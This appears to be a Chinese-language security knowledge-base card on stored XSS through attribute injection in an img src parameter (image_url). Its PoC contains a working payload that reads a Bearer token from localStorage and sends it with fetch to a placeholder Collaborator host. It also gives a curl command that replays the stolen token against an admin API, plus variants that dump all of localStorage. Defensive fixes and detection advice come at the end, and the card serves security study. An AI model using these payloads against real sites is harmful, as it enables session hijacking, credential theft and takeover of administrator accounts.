---
id: web-generic-xss-img-attr-injection-localstorage-token-exfil
title: img 属性注入存储型 XSS 读取 localStorage 中的 Bearer Token 并带外接管后台
type: scenario
domain: web
path: web/generic/xss
technique: stored-xss-attribute-injection-localstorage-token-theft
tags:
- xss
- stored-xss
- attribute-injection
- localstorage
- bearer-token
- session-hijacking
- data-exfiltration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V883
  verified_at: '2026-11-17T02:18:49+08:00'
  notes: 已对照原文与10张图核对：image_url 拼入 img src 后传 xxx test 得 <img src="xxx "="tests1600">、onerror=alert(document.cookie) 弹窗（图07）、应用以 JSON 存 Bearer Token 于本地存储、JSON.parse(localStorage.getItem(KEY)).access_token 读取并经 fetch 带外到 Collaborator（图12 token inside）均与原文一致；PoC 与原文 payload 等价。未验证点：原文未演示用窃得 token 重放后台接口（卡内为合理后续步骤）；无版本；frontmatter 无 sources/source_url。dedup 近邻 img 属性逃逸与 localStorage 通用外带卡机制/入口不同，非同一链；dup-scan 旧报告未含本卡。
url: /docs/web/generic/xss/web-generic-xss-img-attr-injection-localstorage-token-exfil/
draft: false
kb_aliases:
- image_url 属性注入 XSS
- img onerror 读取 localStorage
- localStorage access_token 窃取
- XSS 非 cookie 凭证窃取
- Bearer Token 带外
- 本地存储明文密码窃取
---

## 一句话结论

文件上传回显把 `image_url` 直接拼进 `<img src="...">` 时，用空格加事件处理器 fuzz 出属性注入即可形成存储型 XSS；由于应用把 Bearer Token（甚至明文账号密码）存在 localStorage/sessionStorage 而非 httpOnly Cookie，XSS 可用 `JSON.parse(localStorage.getItem('KEY')).access_token` 取出令牌并 `fetch` 到 Collaborator，进而以该令牌调用后台 API 接管账号。

## 原理

- **属性上下文注入**：服务端把 URL 参数拼进 `<img src="<参数>">` 并再拼接尺寸后缀（如 `s1600`）。参数值中的空格/引号/等号会改变 HTML 词法：实测传入 `xxx test` 时返回 `<img src="xxx "="tests1600">`，说明空格后出现了新的属性名位置；把 `onerror` 等事件属性塞入该位置并被浏览器解析为 `<img>` 的合法属性后，加载失败即触发脚本。
- **存储型而非反射**：`image_url` 的拼接结果被保存并在后台/前台页面渲染，任何访问该内容的用户（包括管理员）都会触发，攻击者不需要构造一次性链接。
- **localStorage 的信任边界**：Web Storage 按源隔离，同源 JS 拥有完全读写权限；与 httpOnly Cookie 不同，localStorage 中的令牌对任何 XSS 都可见。应用常把登录返回的 JSON（含 `access_token`/`refresh_token`）原样存成字符串，XSS 用 `localStorage.getItem` 取字符串、`JSON.parse` 取字段即可。
- **带外通道**：XSS 里用 `fetch('https://collaborator/'+token)` 或 `new Image().src=...` 把令牌拼到 URL；攻击者在 Collaborator/DNSLog 侧即可看到。若页面有 CSP 限制 connect-src，可改用 img 信标或跳转。
- **为何危害高于 Cookie 窃取**：Bearer Token 通常用于 API 鉴权且可能长期有效；拿到后可离线重放（`Authorization: Bearer <token>`），即使修改密码，旧 token 在过期前仍有效。

## 触发条件

- 存在把用户可控参数拼进 HTML 属性（如 `src="..."`）并落库/回显的存储型 XSS。
- 应用把认证令牌/敏感数据放在 localStorage、sessionStorage 或 IndexedDB，而不是 httpOnly Cookie。
- 页面 CSP 未禁止外部请求（或可用图片信标/DNS 外带），攻击者有可控带外接收端。
- 触发页面对受害者（如管理员）可达。

## 利用步骤

1. 确认拼接上下文：上传/填表时抓包，把 `image_url` 等参数改成 `xxx test`，观察返回 HTML 中属性是否被空格/引号拆开。
2. 属性注入 fuzz：依次尝试 `xxx  onerror=alert(1)`、`xxx  onerror=alert(document.domain)`，确认事件属性被解析且页面弹窗；被过滤时用大小写、换行、注释、逗号表达式替代分号。
3. 枚举存储：在控制台查看 Application → Local Storage / Session Storage，记录关键 key（如 `branch_session_first`）与 JSON 结构。
4. 构造读取语句：`JSON.parse(localStorage.getItem('KEY')).access_token`；若 key 未知，可遍历 `Object.keys(localStorage)` 或直接带出整个 `JSON.stringify(localStorage)`。
5. 带外：`onerror=token=JSON.parse(localStorage.getItem('KEY')).access_token,url='https://COLLAB/'+token,fetch(url);`，提交并在 Collaborator 查看 HTTP 回连中的 token。
6. 重放令牌：用 `curl -H "Authorization: Bearer <token>" https://target/api/...` 调用后台接口验证接管；若 localStorage 中还存了用户名/明文密码，也可直接登录。
7. 清理：删除注入的图片记录/上传内容，避免二次触发。

## PoC

```text
# 1) 属性注入探测
image_url = xxx  onerror=alert(document.cookie);

# 2) 读取 localStorage 中的 token
token = JSON.parse(localStorage.getItem('KEYNAME')).access_token

# 3) 最终存储型 payload（逗号表达式避免分号）
"xxx  onerror=token=JSON.parse(localStorage.getItem('KEYNAME')).access_token,url='https://COLLAB/'+token,fetch(url);"
```

```text
# 4) 令牌重放
curl -H "Authorization: Bearer <token>" https://target/api/admin/profile
```

## 变体与关联

- 变体：令牌存在 sessionStorage/IndexedDB/内存变量（`window.__TOKEN__`）时，替换读取语句；可先用 `JSON.stringify(localStorage)` 一次性带出全部键值再离线筛选。
- 变体：同时存在 Cookie 与会话存储时，优先带出 localStorage 中的长期 token；若为 JWT，可解码看 exp 与权限。
- 关联：[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]（外带通道与 CSP 绕过）、[[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]（属性逃逸 + 事件处理器构造）、[[web-generic-xss-browser-ntp-cookie-localstorage-privileged-page-takeover]]（localStorage 投毒控制内置页）。

## 检测与防御

- 修复：`image_url` 等参数输出到 HTML 属性前做上下文相关的 HTML 实体编码（`"`→`&quot;`、`<`→`&lt;` 等），并对 URL 做协议/白名单校验；拼接 `src` 时不要依赖客户端渲染。
- 加固：不要在 localStorage 存长期 Bearer Token 或明文密码，改用 httpOnly+Secure+SameSite Cookie 与短时效 token；配置 CSP（限制 script-src/connect-src）降低 XSS 外带能力。
- 检测：监控页面中出现非白名单外域请求、Collaborator/DNSLog 类域名回连；审计 `image_url` 等字段的异常字符（空格+`onerror`、引号、等号）；对后台页面的存储型输入做定期扫描。
